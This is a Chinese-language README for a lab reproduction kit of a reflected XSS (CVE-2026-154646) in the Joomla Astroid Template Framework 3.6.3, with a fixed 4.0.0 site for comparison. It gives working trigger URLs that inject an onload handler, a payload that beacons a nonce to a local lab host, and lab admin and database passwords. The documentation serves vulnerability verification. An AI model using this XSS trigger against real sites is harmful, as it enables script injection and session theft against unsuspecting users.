# Astroid Template Framework 3.6.3（Joomla 扩展）—— 复现镜像 + CVE-2026-154646 复现交付

本目录是交付根目录，包含一个基于 **Astroid Template Framework 3.6.3**（Joomla 扩展；漏洞版）与
**4.0.0**（修复对照，同一镜像内另一个站点）的复现镜像（`role=repro`），以及一条漏洞复现三件套
（PoC / PCAP / 报告）：

- 种子 `CVE-2026-154646`（CVSS 3.1 **8.4 HIGH**，CWE-79）：Astroid Framework 的
  `Document::getBodyClass()` 把请求参数 `view` 以 `STRING` 过滤（仅去标签，不转义）后拼进
  `<body class="… view-<view> …">`，模板 `astroid_three/index.php` 再原样 echo，攻击者可用构造链接
  逃出 `class` 属性注入 `onload` 事件处理器执行 JavaScript。修复于 4.0.0（`view` 改 `CMD` 过滤 +
  返回串 `htmlspecialchars(..., ENT_QUOTES)`）。
- 实测可用触发：`GET /index.php?option=com_ajax&view=featured" onload="<JS>"&format=html`（无需认证）。
  `option` 参数在本环境不可注入（见报告 §2 与 §7，如实记录了与公告的差异）。

交付契约与证据：

- `MANIFEST.json` —— 镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP sha256/帧数
- `REPORT-CVE-2026-154646.md` —— 漏洞复现报告（结论/对照/PCAP 关键帧/边界）
- `poc/cve-2026-154646.py` —— 可独立运行的 PoC（宿主 HTTP 断言 + 容器内 headless Chromium 受害者），
  末行 `REPRO_VERDICT: PASS|FAIL|UNVERIFIED`
- `evidence/CVE-2026-154646.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-154646-nvd-candidates.md` —— NVD/CVE.org 扩展检索候选文档（通道 `cveorg`，命中 9，
  全部 `version-mismatch` 未选中，无候选复现）
- `astroid_3.6.3_r2.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）

未做（时间限制，如实标注）：同产品 `CVE-2026-154644`、`CVE-2026-154645`、`CVE-2026-154648` 未复现。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-154646 | PASS | 1199 | evidence/CVE-2026-154646.pcap | poc/cve-2026-154646.py | REPORT-CVE-2026-154646.md | 3.6.3 option=com_ajax&view=<crafted>&format=html returned HTTP 200 with body tag '<body class="site astroid-framework com-ajax view-featured" onload="window.__astroid_xss=1;new Image().src=\'http://172.17.0.1:38088/b?n=RV-68ea8af4ce9b17974b7bd110&f=onload\'" layout-default guest-user astroid-header-hori'; headless Chromium victim executed injected onload (window.__astroid_xss=1, onload_attr="window.__astroid_xss=1;new Image().src='http://172.17.0.1:38088/b?n=RV-68ea8af4ce9b17974b7bd110&f=onload'") and beaconed nonce RV-68ea8af4ce9b17974b7bd110 from 172.17.0.2; 4.0.0 control rendered sanitised class '<body class="site astroid-framework com-ajax view-featuredonloadwindow.__astroid_xss1newImage.srchttp172.17.0.138088bnRV-68ea8af4ce9b17974b7bd110fonload layout-', no execution, no beacon; baseline no execution |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准；无 .tar.sha256 伴生文件）
sha256sum astroid_3.6.3_r2.tar        # 1e37c7b5a2f616b9ea80dee2b0e4ba5b0c942bf96390f1538ba12dd3fedc6104
stat -c%s astroid_3.6.3_r2.tar        # 1796535808

# 2) 导入
docker load -i astroid_3.6.3_r2.tar
docker images | grep astroid_3.6.3-r2
docker image inspect --format '{{.Id}}' astroid:3.6.3-r2
#   -> sha256:3bbaa79bd5615db49e4eb24306453d3fba89b3c41ccbf2603895230362096188（与 MANIFEST image.digest 一致）
```

说明：本地构建标签带配置的私有命名空间前缀（`<prefix>/astroid:3.6.3-r2`，前缀见部署配置的
`image_prefix`；`<prefix>` 是敏感字面量，交付物里不写全），tar 导入后按 `docker images` 取实际镜像名即可，
两者 digest 相同。

## 启动（复现环境）

```bash
docker rm -f astroid_r2_cve154646 2>/dev/null || true
docker run -d --name astroid_r2_cve154646 \
  -p 127.0.0.1:18180:80 -p 127.0.0.1:18181:8080 \
  -p 172.17.0.1:18180:80 -p 172.17.0.1:18181:8080 \
  -p 127.0.0.1:39525:9515 \
  astroid:3.6.3-r2
# 约 15 秒后 healthy
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:18180/index.php?option=com_ajax&view=featured&format=html'   # 200
curl -sS --noproxy '*' http://127.0.0.1:39525/status   # chromedriver ready
```

端口/角色：

| 宿主端口 | 容器端口 | 服务 | 说明 |
|---|---|---|---|
| `127.0.0.1:18180`、`172.17.0.1:18180` | 80 | Astroid **3.6.3**（`/var/www/html`） | 漏洞目标（Joomla 5.4.12 + `astroid_three`） |
| `127.0.0.1:18181`、`172.17.0.1:18181` | 8080 | Astroid **4.0.0**（`/var/www/html-fixed`） | 修复对照 |
| `127.0.0.1:39525` | 9515 | chromedriver | 驱动容器内 headless Chromium（PoC 扮演受害者） |

`172.17.0.1` 是默认 docker bridge 网关：容器内的受害者浏览器经它访问宿主机发布端口上的两个站点，
这样「浏览器 → 站点」流量经过宿主 `docker0`，可被 `dumpcap -i any` 抓到（PoC 的 `--gateway` 默认自动读取，
网关不同请显式给 `--gateway <IP>` 并相应调整 `-p` 映射）。

容器内不申请任何特权（无 `--privileged` / `--cap-add` / `--network host`）；抓包在宿主机用 `dumpcap`。

**安全提示**：镜像内是实验室弱口令凭据（Joomla 超级管理员 `admin` / `JoomlaAdmin#2026`；DB 用户
`joomla` / `JoomlaLab2026`，仅 127.0.0.1），**严禁**原样暴露到公网或任何不可信网络；端口请只绑 127.0.0.1。

## 手工复现（不跑 PoC）

```bash
# 3.6.3 触发：响应 body 里出现注入的 onload 属性
curl -sS --noproxy '*' \
  'http://127.0.0.1:18180/index.php?option=com_ajax&view=featured%22%20onload%3D%22window.__x%3D1%22&format=html' \
  | grep -o '<body[^>]*>'
# 4.0.0 对照：view 被 CMD 过滤塌缩进 class，无 onload
curl -sS --noproxy '*' \
  'http://127.0.0.1:18181/index.php?option=com_ajax&view=featured%22%20onload%3D%22window.__x%3D1%22&format=html' \
  | grep -o '<body[^>]*>'
```

## 复现验证（抓包 + nonce 绑定 + 回写 MANIFEST）

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-154646.py \
  --target http://127.0.0.1:18180 --cve CVE-2026-154646 --project . \
  --capture-filter "tcp port 18180 or tcp port 18181" --timeout 200 \
  --force --update-manifest
# 末行：REPRO_VERIFY: PASS
```

门禁/清理：

```bash
bash <kit>/scripts/clean-delivery.sh /home/wsl/chat/astroid_3.6.3_r2   # 末行：CLEAN_DELIVERY: PASS
```
